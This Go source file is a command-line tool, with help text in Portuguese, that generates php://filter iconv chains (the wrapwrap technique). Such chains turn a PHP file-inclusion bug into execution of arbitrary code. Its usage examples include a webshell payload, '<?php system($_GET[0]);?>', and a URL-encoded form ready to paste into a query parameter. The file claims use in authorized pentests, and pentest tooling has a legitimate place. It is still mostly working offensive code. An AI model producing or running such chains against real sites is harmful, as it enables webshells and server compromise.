package main

import (
	"bufio"
	"encoding/base64"
	"encoding/json"
	"flag"
	"fmt"
	"net/url"
	"os"
	"regexp"
	"strings"
	"time"
)

const (
	toolName = "php_filter_chain_generator"
	versao   = "1.0"
)

func main() {
	fs := flag.NewFlagSet(toolName, flag.ContinueOnError)
	fs.SetOutput(os.Stderr)
	var (
		chain    = fs.String("chain", "", "payload PHP a sintetizar (ex.: \"<?php system($_GET[0]);?>\")")
		rawb64   = fs.String("rawbase64", "", "em vez de -chain: um valor já em base64 para testar; gera a cadeia em modo debug (sem o base64-decode final), útil para depurar")
		resource = fs.String("resource", "php://temp", "sufixo resource= da cadeia (o recurso vazio de partida)")
		urlenc   = fs.Bool("urlencode", false, "URL-encoda a cadeia na saída (para colar direto num parâmetro de query)")
		jsonF    = fs.Bool("json", false, "emite NDJSON em vez de texto (contrato ../EVENTOS.md): begin, chain, end")
		mostrarV = fs.Bool("v", false, "imprime a versão e sai")
	)
	fs.Usage = func() {
		w := fs.Output()
		fmt.Fprintf(w, `%s v%s — gerador de cadeia php://filter (técnica wrapwrap / synacktiv)

Gera a string php://filter/.../resource=... que, ao ser LIDA pelo PHP, materializa
um payload arbitrário a partir de um recurso vazio. Só GERA a string: não toca em
nenhum alvo. Uso em pentest AUTORIZADO.

USO:
  %s -chain '<?php system($_GET[0]);?>' [-resource php://temp] [-urlencode] [-json]
  %s -rawbase64 PD9waHAgcGhwaW5mbygpOz8+ [-json]

FLAGS:
`, toolName, versao, toolName, toolName)
		fs.PrintDefaults()
		fmt.Fprintf(w, `
EXEMPLOS:
  # cadeia que injeta uma webshell simples a partir de php://temp vazio
  %s -chain '<?php system($_GET[0]);?>'

  # pronta para colar num parâmetro de query (ex.: ?page=<saída>)
  %s -chain '<?php phpinfo();?>' -urlencode

  # saída estruturada para o motor consumir
  %s -chain '<?php phpinfo();?>' -json

FORMATO -json (NDJSON, um objeto por linha):
  {"kind":"begin","tool":"%s","v":1,"argv":[...],"start":"RFC3339"}
  {"kind":"chain","tool":"%s","payload":"...","base64":"...","resource":"...","chain":"php://filter/...","chain_urlencoded":"..."}
  {"kind":"end","tool":"%s","ok":true,"count":1,"dur_ms":N}
  (chain_urlencoded só aparece com -urlencode)
`, toolName, toolName, toolName, toolName, toolName, toolName)
	}

	if err := fs.Parse(os.Args[1:]); err != nil {
		// flag já imprimiu o erro/uso no stderr
		os.Exit(2)
	}
	if *mostrarV {
		fmt.Println(versao)
		return
	}

	// Erro de uso: texto puro no stderr, sem NDJSON (contrato EVENTOS.md).
	if *chain == "" && *rawb64 == "" {
		fmt.Fprintln(os.Stderr, "erro: informe -chain <payload> (ou -rawbase64 <b64>). Veja -h.")
		fs.Usage()
		os.Exit(2)
	}
	if *chain != "" && *rawb64 != "" {
		fmt.Fprintln(os.Stderr, "erro: use -chain OU -rawbase64, não os dois.")
		os.Exit(2)
	}

	inicio := time.Now()
	out := bufio.NewWriter(os.Stdout)
	defer out.Flush()

	var jenc *json.Encoder
	if *jsonF {
		jenc = json.NewEncoder(out)
		jenc.SetEscapeHTML(false)
		jenc.Encode(map[string]any{
			"kind":  "begin",
			"tool":  toolName,
			"v":     1,
			"argv":  os.Args[1:],
			"start": inicio.UTC().Format(time.RFC3339),
		})
		out.Flush()
	}

	fatal := func(msg string) {
		if *jsonF {
			jenc.Encode(map[string]any{
				"kind": "end", "tool": toolName, "ok": false, "count": 0,
				"dur_ms": time.Since(inicio).Milliseconds(), "err": msg,
			})
			out.Flush()
		} else {
			fmt.Fprintln(os.Stderr, "erro:", msg)
		}
		os.Exit(1)
	}

	// Calcula o base64 de partida e monta a cadeia.
	var (
		payload   string // o que o alvo vai materializar (só informativo quando -rawbase64)
		b64       string // base64 (sem padding) efetivamente codificado na cadeia
		debugMode bool
	)
	switch {
	case *chain != "":
		payload = *chain
		b64 = base64.RawStdEncoding.EncodeToString([]byte(*chain))
		debugMode = false
	default: // *rawb64 != ""
		b64 = strings.ReplaceAll(*rawb64, "=", "")
		if !regexp.MustCompile(`^[A-Za-z0-9+/]*$`).MatchString(b64) {
			fatal("rawbase64 inválido: só são aceitos caracteres do alfabeto base64 ([A-Za-z0-9+/])")
		}
		payload = "" // desconhecido/cru em modo rawbase64
		debugMode = true
	}

	cadeia := gerarCadeiaFiltro(b64, *resource, debugMode)
	cadeiaURL := url.QueryEscape(cadeia)

	if *jsonF {
		rec := map[string]any{
			"kind":     "chain",
			"tool":     toolName,
			"base64":   b64,
			"resource": *resource,
			"chain":    cadeia,
			"debug":    debugMode,
		}
		if payload != "" {
			rec["payload"] = payload
		}
		if *urlenc {
			rec["chain_urlencoded"] = cadeiaURL
		}
		jenc.Encode(rec)
		jenc.Encode(map[string]any{
			"kind": "end", "tool": toolName, "ok": true, "count": 1,
			"dur_ms": time.Since(inicio).Milliseconds(),
		})
		out.Flush()
		return
	}

	// Saída humana: nota informativa no stderr, a cadeia (pura) no stdout.
	if payload != "" {
		fmt.Fprintf(os.Stderr, "[+] cadeia que gera: %s  (base64: %s)\n", payload, b64)
	} else {
		fmt.Fprintf(os.Stderr, "[+] modo debug (rawbase64: %s)\n", b64)
	}
	if *urlenc {
		fmt.Fprintln(out, cadeiaURL)
	} else {
		fmt.Fprintln(out, cadeia)
	}
}

func gerarCadeiaFiltro(b64, resource string, debug bool) string {
	var b strings.Builder
	b.WriteString("convert.iconv.UTF8.CSISO2022KR|")
	b.WriteString("convert.base64-encode|")
	b.WriteString("convert.iconv.UTF8.UTF7|")

	for i := len(b64) - 1; i >= 0; i-- {
		c := string(b64[i])
		b.WriteString(conversions[c])
		b.WriteString("|")
		b.WriteString("convert.base64-decode|")
		b.WriteString("convert.base64-encode|")
		b.WriteString("convert.iconv.UTF8.UTF7|")
	}
	if !debug {
		b.WriteString("convert.base64-decode")
	}
	return "php://filter/" + b.String() + "/resource=" + resource
}
